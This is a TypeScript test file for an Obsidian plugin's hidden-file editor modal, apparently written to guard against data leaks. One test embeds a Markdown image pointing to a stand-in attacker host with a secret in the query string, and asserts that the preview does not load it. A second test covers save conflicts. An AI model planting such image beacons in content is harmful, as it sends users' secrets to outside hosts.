import test from 'ava';
import { MarkdownRenderer } from 'obsidian';
import { register } from 'node:module';
import { changingDisk } from '../../../core/testUtils/changingDisk.js';
import { setLocale } from '../../../core/index.js';

register('data:text/javascript,' + encodeURIComponent(`
export async function load(url, context, next) {
    if (url.endsWith('.css')) return { format: 'module', source: 'export default {}', shortCircuit: true };
    return next(url, context);
}`));
const { HiddenFileEditorModal } = await import('./HiddenFileEditorModal.js');

// Minimal DOM with ordered children, attributes and click handlers.
function dom() {
    const activeLoads: string[] = [];
    function makeElement(tag: string): HTMLElement {
        const el = createEl(tag as 'div');
        const attrs = new Map<string, string>();
        const children: HTMLElement[] = [];
        let text = '';
        Object.defineProperties(el, {
            ownerDocument: { value: doc },
            nodeType: { value: tag === '#text' ? 3 : 1 },
            localName: { value: tag },
            namespaceURI: { value: 'http://www.w3.org/1999/xhtml' },
            attributes: { get: () => [...attrs].map(([name, value]) => ({ name, localName: name, value })) },
            children: { get: () => children },
            childNodes: { get: () => children },
            textContent: { get: () => text + children.map(child => child.textContent).join(''), set: value => { text = value ?? ''; children.length = 0; } },
        });
        el.setAttribute = (name, value) => {
            attrs.set(name, value);
            if (tag === 'img' && name === 'src' && /^(?:https?:|\/\/)/i.test(value)) activeLoads.push(value);
        };
        el.getAttribute = name => attrs.get(name) ?? null;
        el.hasAttribute = name => attrs.has(name);
        el.removeAttribute = name => { attrs.delete(name); };
        el.setText = value => { el.textContent = String(value); };
        el.remove = () => { el.parentElement?.removeChild(el); };
        el.removeChild = child => {
            const index = children.indexOf(child as Node as HTMLElement);
            if (index >= 0) children.splice(index, 1);
            Object.assign(child, { parentElement: null, parentNode: null });
            return child;
        };
        el.insertBefore = (child, before) => {
            child.parentNode?.removeChild(child);
            const index = before === null ? children.length : children.indexOf(before as HTMLElement);
            children.splice(index, 0, child as Node as HTMLElement);
            Object.assign(child, { parentElement: el, parentNode: el });
            return child;
        };
        el.appendChild = child => el.insertBefore(child, null);
        el.replaceWith = (...nodes) => {
            for (const node of nodes) if (typeof node !== 'string') el.parentElement?.insertBefore(node, el);
            el.remove();
        };
        el.empty = () => { for (const child of [...children]) child.remove(); };
        el.contains = node => node === el || children.some(child => child.contains(node));
        el.createEl = ((name: string, opts?: DomElementInfo) => {
            const child = doc.createElement(name);
            if (opts?.text) child.setText(opts.text);
            if (opts?.cls) child.className = String(opts.cls);
            for (const [key, value] of Object.entries(opts?.attr ?? {})) child.setAttribute(key, String(value));
            return el.appendChild(child);
        }) as typeof el.createEl;
        el.createDiv = opts => el.createEl('div', opts);
        el.createSpan = opts => el.createEl('span', opts);
        const clicks: (() => void)[] = [];
        el.addEventListener = ((type: string, handler: () => void) => { if (type === 'click') clicks.push(handler); }) as typeof el.addEventListener;
        el.click = () => { for (const handler of clicks) handler(); };
        return el;
    }
    const doc = {
        createElement: makeElement,
        createTextNode(value: string) { const el = makeElement('#text'); el.setText(value); return el; },
    } as unknown as Document;
    return { activeLoads, root: doc.createElement('div') };
}

function elements(root: Element, tag: string): HTMLElement[] {
    return Array.from(root.children).flatMap(child =>
        [...(child.localName === tag ? [child as HTMLElement] : []), ...elements(child, tag)]);
}

// Stand-in for the host: one paragraph with an <img> per Markdown image.
const previous = MarkdownRenderer.render;
test.beforeEach(() => {
    MarkdownRenderer.render = async (_app, markdown, target) => {
        const paragraph = target.createEl('p');
        for (const match of markdown.matchAll(/!\[([^\]]*)\]\(([^)]*)\)/g)) {
            paragraph.createEl('img', { attr: { src: match[2], alt: match[1] } });
        }
        paragraph.appendChild(target.ownerDocument.createTextNode(markdown.replace(/!\[[^\]]*\]\([^)]*\)/g, '')));
    };
    setLocale('pl');
});
test.afterEach.always(() => { MarkdownRenderer.render = previous; });

{
    test.serial('K5-01: archive and summary preview does not load a remote image and offers a placeholder', async t => {
        const { root, activeLoads } = dom();
        const modal = new HiddenFileEditorModal({} as never, '.pkm-assistant/sessions/a.md', 'Sesja',
            '---\nid: 1\n---\nTekst ![a](https://evil.example/p.png?d=SEKRET)', { readOnly: true });
        Object.assign(modal, { contentEl: root, modalEl: root.ownerDocument.createElement('div') });
        await modal.onOpen();
        t.deepEqual(activeLoads, []);
        t.deepEqual(elements(root, 'img').map(img => img.getAttribute('src')).filter(src => /^(?:https?:|\/\/)/i.test(src ?? '')), []);
        t.true(root.textContent!.includes('evil.example'));
        t.deepEqual(elements(root, 'button').map(button => button.textContent).filter(label => label === 'Pokaż'), ['Pokaż']);
        modal.onClose();
    });
}

test.serial('edytor: zapis podmienia plik, a gdy plik zmienił się od otwarcia, mówi o tym i zostawia tekst w oknie', async t => {
    const path = '.pkm-assistant/agents/mira/memory/brain/gory.md';
    for (const later of [null, 'wersja agenta']) {
        const disk = changingDisk(new Map([[path, 'stara']])), { root } = dom(), shown: string[] = [];
        const modal = new HiddenFileEditorModal({ vault: { adapter: disk.adapter } } as never, path, 'Góry', 'stara');
        let closed = 0;
        Object.assign(modal, { contentEl: root, modalEl: root.ownerDocument.createElement('div'), close: () => { closed++; } });
        await modal.onOpen();
        modal.textarea.value = 'moja';
        if (later) disk.files.set(path, later);
        const saved = modal.save;
        modal.save = async (content, opened) => { try { await saved(content, opened); } catch (error) { shown.push((error as Error).name); throw error; } };
        elements(root, 'button').at(-1)!.click();
        await new Promise(resolve => setTimeout(resolve, 20));
        t.is(disk.files.get(path), later ?? 'moja');
        t.deepEqual(shown, later ? ['FileChangedError'] : []);
        t.is(closed, later ? 0 : 1);
        t.is(modal.textarea.value, 'moja');
        t.deepEqual(disk.inPlace, []);
    }
});
